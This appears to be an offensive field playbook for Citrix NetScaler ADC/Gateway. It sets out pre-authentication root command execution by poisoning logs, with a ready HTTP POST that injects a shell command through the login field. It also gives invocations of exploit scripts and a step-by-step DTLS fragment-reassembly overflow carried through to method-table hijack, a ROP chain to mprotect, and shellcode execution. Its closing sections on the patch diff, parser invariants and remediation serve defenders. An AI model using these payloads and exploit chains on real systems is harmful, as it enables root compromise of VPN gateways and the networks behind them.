# Citrix NetScaler ADC / Gateway — Field Playbook

## Scope separation: management plane vs. VPN data plane

**When to use:** Any NetScaler engagement where the web UI is reachable and a VPN virtual server exists. Treat them as two independent test surfaces; a clean web plane says nothing about the DTLS/VPN plane.

Numbered actions:

1. Enumerate the management plane over TCP.
2. Enumerate the VPN data plane over UDP — a DTLS VPN virtual server **listens on the configured SSL VPN virtual server's IP and port**, not necessarily on the interface you assume.
3. Read the target's virtual-server configuration to confirm the DTLS port before relying on any default.
4. Note DTLS is **enabled by default** on VPN virtual servers unless explicitly configured with `-dtls OFF`.

```bash
nmap -Pn -sV -p80,443
nmap -Pn -sU -sV -p9462
```

> The `9462` example above is one research artifact's service port. The configured port may differ — identify it from the target configuration before depending on this example.

---

## Fingerprinting the build from the language bundle

**When to use:** You need a definitive build/version for bulletin matching, and the portal is reachable unauthenticated.

Preconditions: the Gateway portal serves `/vpn/js/rdx/core/lang/rdx_en.json.gz` without authentication (older/managed portal behavior).

Numbered actions:

1. Fetch the raw gzip file **without decompressing it**.
2. Verify the magic bytes `1f 8b 08 08` and that the original filename `rdx_en.json` appears in the gzip header.
3. Read bytes 4–7 as a **little-endian Unix timestamp** — this is the gzip file modification time, which Fox-IT uses to fingerprint known builds.
4. Map the timestamp to a build string with Fox-IT's script. A timestamp **missing from the mapping means "unknown version", not "unaffected"**.

```bash
curl -sk https://<target>/vpn/js/rdx/core/lang/rdx_en.json.gz -o rdx_en.json.gz
python3 -c 'import sys,datetime;d=open("rdx_en.json.gz","rb").read(100);assert d[:4]==b"\x1f\x8b\x08\x08" and b"rdx_en.json" in d;s=int.from_bytes(d[4:8],"little");print(s,datetime.datetime.fromtimestamp(s,datetime.timezone.utc))'
python3 scan-citrix-netscaler-version.py https://<target>/ --json
```

---

## Pre-authentication log poisoning to root command execution

**When to use:** You have an unpatched NetScaler (see fixed builds below) and need pre-auth root command execution without valid credentials.

Mechanism: the diagnostic script `ns_monuploadd_err.pl` parses a forged Pitboss failure log line; the extracted **core-file name** is interpolated into a backtick `find` command, yielding root command execution.

Preconditions:
- Vulnerable (unpatched) build. Citrix lists this issue as affecting the **default configuration**.
- Log collection happens on a schedule; **collection may run up to 24 hours later**.
- The HTTP response or a reflected login value is **not** evidence of execution — the sink is a log processor, not the request handler.

Numbered actions:

1. Locate the pre-auth login form: `/nf/auth/doAuthentication.do` (form-encoded POST, `Content-Type: application/x-www-form-urlencoded`).
2. Plant the Pitboss-looking string in the `login` value. The URL-encoded login value reaches authentication logs **even when login fails** — failed auth is sufficient, success is not required.
3. URL-encode the payload. `urlencode_all` is a Burp Hackvertor transformation, **not** a literal field value; the raw form below must be encoded before sending.
4. Wait for log collection, or — only if you have local appliance access — force processing.

```bash
POST /nf/auth/doAuthentication.do HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded

login= pitboss PPE unexpectedly died NSPPE;id>/var/tmp/proof;# X &passwd=x&savecredentials=false&nsg-x1-logon-button=Log+On
```

```bash
# Local appliance access only: force log processing
/netscaler/ns_monuploadd_err.pl -WR
```

Alternate carriers: any **unauthenticated** input that reaches a log consumed by this script works the same way. Researchers also identify logged request parameters and headers, including `User-Agent`, as carriers.

Published remote artifact (active root-command-injection PoC, **not** a passive scanner; it only sends the request and tells you to wait — it does not implement remote force-pickup or verify execution):

```bash
python3 watchTowr-vs-Citrix-Netscaler-CVE-2026-88771.py \
  --target https://<target>/ --command 'id>/var/tmp/proof'
```

Fixed behavior for comparison: the patched diagnostic code derives the core name only from an `NSPPE-\d{2}` engine name plus a numeric PID, and passes `find` arguments **separately instead of through a shell**.

---

## Reboot-triggered processing of a poisoned log

**When to use:** You cannot wait for scheduled collection and want a second, crash-driven trigger to force the log processor to run.

Numbered actions:

1. Establish the log-poisoning flaw (previous technique) — it is a hard prerequisite.
2. Trigger a **separate crash path** that produces repeated `nsaaad` failures and a Pitboss reboot (SAML parser crash is the observed trigger).
3. After the reboot, the post-reboot call-home handler processes the retained poisoned log text and executes the planted command as root. Later reboots repeat the execution.

```text
Trigger: SAML parser crash -> repeated nsaaad failures -> Pitboss reboot
        -> post-reboot call-home handler -> retained poisoned log -> root command execution
```

Caveats: the crash is the trigger, the shell sink is separate. The crash request was **not published**, so this is an observation, not a reproducible remote force-pickup procedure. Test the SAML surface separately.

---

## DTLS cookie exchange is not authentication

**When to use:** Before writing any DTLS parser test, so you don't mistake the cookie handshake for an authorization boundary.

Mechanism: DTLS 1.2 answers the first ClientHello with a **HelloVerifyRequest** containing a stateless cookie; the client repeats the ClientHello with that cookie. This proves only that the client can receive traffic at the claimed source address.

Numbered actions:

1. Open **one** connected UDP socket and keep it for the entire sequence (reconnecting invalidates the source-address proof).
2. Send a small ClientHello **without** a cookie.
3. Parse the cookie out of the HelloVerifyRequest.
4. Send a second ClientHello carrying that cookie.
5. Receive the server flight.
6. Exercise the handshake parser **now** — the record parsing and reassembly code is reachable post-cookie, pre-login.

```text
ClientHello (no cookie)  ->  HelloVerifyRequest (cookie)  ->  ClientHello (cookie)  ->  server flight
```

Why it matters: this exchange only makes spoofed-source traffic harder. It leaves the **post-cookie record and reassembly code** reachable without any user login.

---

## Handshake-length confusion to cumulative overflow

**When to use:** You are testing a fragmented-handshake parser where length fields may be interpreted inconsistently between stages.

Field semantics (independent per fragment):

| Field | Meaning |
|---|---|
| `length` | total **logical** handshake message length |
| `message_seq` | logical message sequence number |
| `fragment_offset` | byte offset of this fragment within the logical message |
| `fragment_length` | bytes supplied by **this** fragment |

The bug class: the **record walker** uses `length` to locate the next handshake header, while **reassembly** uses `fragment_length` to account for the current message. Both interpretations satisfy a size equation but consume different physical bytes.

Reference layout — one 1,459-byte record body:

```text
12-byte primary header: length=120, message_seq=2,
                        fragment_offset=i, fragment_length=1
120-byte primary area
12-byte hidden header:  length=1434, message_seq=3,
                        fragment_offset=0, fragment_length=1434
1,315 remaining bytes
```

```text
declared fragments: 12 + 1 + 12 + 1434 = 1459
physical layout:    12 + 120 + 12 + 1315 = 1459
```

Numbered actions:

1. Send **120 records**, with primary fragment offsets `0..119`.
2. Reassembly then sees all 120 positions of `message_seq=2` and declares the message **complete**, while the backing NetScaler Buffer (NSB) chain still retains nearly the full record from every fragment.
3. Recognize the reusable pattern: **logical reassembly completion is computed from fragment spans, but a later stage consumes unsliced backing buffers.**

Byte accounting for the vulnerable `nsppe` build:

```text
NSB bytes  = 1459 + (119 * 1447) = 173652
copied     = 13 + 173652          = 173665
capacity   = 0x8c00               = 35840
overflow   = 137825
```

Per-NSB contribution: the first NSB contributes 1,459 bytes; each later NSB contributes **1,447** because its first 12-byte handshake header is skipped. The vulnerable build also prepends a saved **13-byte record header** before flattening the chain into a fixed `0x8c00`-byte `.bss` scratch buffer.

---

## Patch-diff audit heuristic for fragmented parsers

**When to use:** Auditing a different product's fragmented protocol, or confirming a vendor fix, without the original PoC.

The meaningful fix between NetScaler **14.1-73.30** and **14.1-73.37** is **not** a per-fragment check. The fixed copy loop tracks remaining capacity, subtracts the already-copied header, validates every NSB length before `memcpy`, then decrements on each successful copy:

```c
size_t left = 0x8c00 - saved_header_length;
for (nsb = fragment_chain; nsb != NULL; nsb = nsb->next) {
    if (nsb->length > left)
        return reject_message();
    memcpy(cursor, nsb->data, nsb->length);
    cursor += nsb->length;
    left -= nsb->length;
}
```

Invariants to verify in any fragmented-protocol implementation:

| # | Invariant |
|---|---|
| 1 | `fragment_offset` is validated |
| 2 | `fragment_length` never exceeds the declared logical `length` |
| 3 | The sum of fragment spans for a `message_seq` is compared against the logical `length` |
| 4 | Physical bytes consumed are derived from one consistent interpretation, not a mix |
| 5 | Every buffer length is checked against remaining capacity **before** copy |
| 6 | Remaining capacity is decremented only after a successful copy |
| 7 | The saved-header length is subtracted from capacity up front |

---

## From `.bss` overwrite to control flow

**When to use:** You already have a large forward overwrite primitive and need to convert it into instruction-pointer control.

Observed properties of the analyzed `nsppe-14.1-73.30` binary: **NX enabled, no PIE**.

Numbered actions:

1. Let the large forward overwrite damage an adjacent **global list pointer**.
2. Because there is no PIE, data addresses are stable — restore that pointer and continue corrupting later objects.
3. Replace an object's **method-table pointer**.
4. Populate a **fake table in controlled `.bss` data**.
5. Redirect an indirect call through the forged method slot, waiting for another thread to dispatch through the forged object.

```text
.bs overwrite -> corrupt global list pointer -> restore (no PIE, stable addresses)
              -> corrupt later object -> replace method-table pointer
              -> fake method table in controlled .bss -> indirect call redirected
```

6. With instruction-pointer control, build a ROP chain that loads the System V AMD64 arguments for `mprotect(controlled_page, 0x1000, 7)`.
7. Return into shellcode stored on that page.

Note: this is **not** a classic saved-return-address overwrite — the primitive corrupts adjacent global state and relies on a later dispatch.

---

## Version-specific validation artifact (exploitation check)

**When to use:** You need deterministic confirmation on a **disposable, authorized** appliance whose build exactly matches the hard-coded addresses.

Preconditions and warnings:
- The artifact performs the cookie exchange, sends the 120-record chain, pivots through **hard-coded addresses for 14.1-73.30**, executes shellcode, and writes an attacker-selected file.
- It is an **exploitation check**, not a passive/non-destructive scanner.
- Run only against an authorized disposable appliance matching the expected build exactly. An address/layout mismatch can **crash or corrupt `nsppe`**.

```bash
python3 watchTowr-vs-Citrix-Netscaler-CVE-2026-88772.py \
  --target <target> --port 9462 \
  --path /tmp/watchTowr --content watchTowr
```

---

## Exposure review and remediation

**When to use:** Production assessment where you will not run exploit artifacts. Prefer configuration and version inventory over attack artifacts.

| Fixed build (first patched in branch) | Branch |
|---|---|
| 14.1-73.37 | 14.1 |
| 14.1-FIPS 14.1-73.37 | 14.1 FIPS |
| 13.1-64.23 | 13.1 |
| 13.1-FIPS/NDcPP 13.1-37.279 | 13.1 FIPS / NDcPP |

Numbered actions:

1. Inventory the build per branch using the language-bundle fingerprint technique; treat unmapped timestamps as unknown, not safe.
2. Assess against the vendor security bulletin (CTX697096) — the pre-auth command-execution issue affects the **default configuration**.
3. Where DTLS on VPN virtual servers is not required, disable it (`-dtls OFF`) as defense in depth.
4. **Upgrade rather than treating service disablement as complete remediation.**

```text
Version + config inventory  >  exploit artifacts for production exposure review
```
